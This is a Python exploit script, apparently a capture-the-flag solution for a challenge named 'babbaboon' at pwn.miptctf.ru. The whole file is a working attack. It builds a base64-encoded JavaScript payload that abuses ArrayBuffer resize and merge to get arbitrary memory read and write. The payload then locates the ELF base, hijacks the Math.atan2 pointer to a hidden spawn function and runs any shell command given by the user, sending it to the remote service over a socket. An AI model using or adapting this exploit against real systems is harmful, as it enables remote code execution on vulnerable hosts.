#!/usr/bin/env python3
import argparse
import base64
import json
import socket
import sys
import time


JS_TEMPLATE = (
    "let x=new Uint8Array(8);for(let i=0;i<4;i++)x['p'+i]=i;"
    "const a=new ArrayBuffer(19,{maxByteLength:56});new Uint8Array(a).fill(0x41);"
    "const b=new ArrayBuffer(40),ub=new Uint8Array(b);ub.fill(0x42);"
    "a.merge(a);ArrayBuffer.prototype.resize.call(b,0x100);"
    "eval(`function Q(u,o){let x=0n;for(let i=0;i<8;i++)x|=BigInt(u[o+i])<<(8n*BigInt(i));return x}"
    "function W(u,o,v){v=BigInt(v);for(let i=0;i<8;i++){u[o+i]=Number(v&255n);v>>=8n}}"
    "const c=new ArrayBuffer(40),v=new Uint8Array(c),w=new Uint8Array(b);v.fill(0x43);"
    "const od=Q(w,88),ol=Q(w,96);"
    "let s=Q(w,64);W(w,88,s);let r=new Uint8Array(c);s=Q(r,0);W(w,88,s);r=new Uint8Array(c);s=Q(r,0);"
    "W(w,88,s);W(w,96,0x40n);r=new Uint8Array(c);let n=Q(r,0);"
    "W(w,88,n);W(w,96,0x1000n);let e=0n;"
    "for(let p=n&~0xfffn;!e&&p>n-0x2000000n;p-=0x1000n){W(w,88,p);r=new Uint8Array(c);if(r[0]==127&&r[1]==69&&r[2]==76&&r[3]==70)e=p}"
    "v.x=Math.atan2;let vp=Q(w,104)&0xffffffffffffn;W(w,88,vp);W(w,96,0x20n);r=new Uint8Array(c);"
    "let sl=Q(r,8);W(w,88,sl);r=new Uint8Array(c);let f=Q(r,0)&0xffffffffffffn;"
    "W(w,88,f+0x20n);W(w,96,8n);r=new Uint8Array(c);W(r,0,e+0x16ec230n);"
    "W(w,88,od);W(w,96,ol);"
    "Math.atan2(__CMD__)`)\n"
)


def build_payload(command: str) -> bytes:
    script = JS_TEMPLATE.replace("__CMD__", json.dumps(command))
    if len(script.encode()) >= 0x1000:
        raise ValueError("payload is too large")
    return base64.b64encode(script.encode()) + b"\n"


def attempt(host: str, port: int, payload: bytes, timeout: float) -> bytes:
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        try:
            sock.recv(4096)
        except socket.timeout:
            pass
        sock.sendall(payload)
        chunks = []
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Exploit babbaboon and run an arbitrary shell command via hidden js::shell::os_spawn."
    )
    parser.add_argument("--host", default="pwn.miptctf.ru")
    parser.add_argument("--port", type=int, default=45003)
    parser.add_argument("--tries", type=int, default=20)
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument(
        "--cmd",
        default="/app/readflag",
        help="Shell command passed to js::shell::os_spawn (default: /app/readflag)",
    )
    args = parser.parse_args()

    payload = build_payload(args.cmd)
    sys.stderr.write(
        f"[+] payload={len(payload) - 1} bytes base64, command={args.cmd!r}, tries={args.tries}\n"
    )

    for i in range(1, args.tries + 1):
        try:
            out = attempt(args.host, args.port, payload, args.timeout)
        except Exception as exc:
            sys.stderr.write(f"[!] try {i}: {exc}\n")
            time.sleep(0.2)
            continue

        if out:
            sys.stderr.write(f"[+] try {i}: got {len(out)} bytes\n")
            sys.stdout.buffer.write(out)
            return 0

        sys.stderr.write(f"[-] try {i}: empty output\n")
        time.sleep(0.2)

    return 1


if __name__ == "__main__":
    raise SystemExit(main())
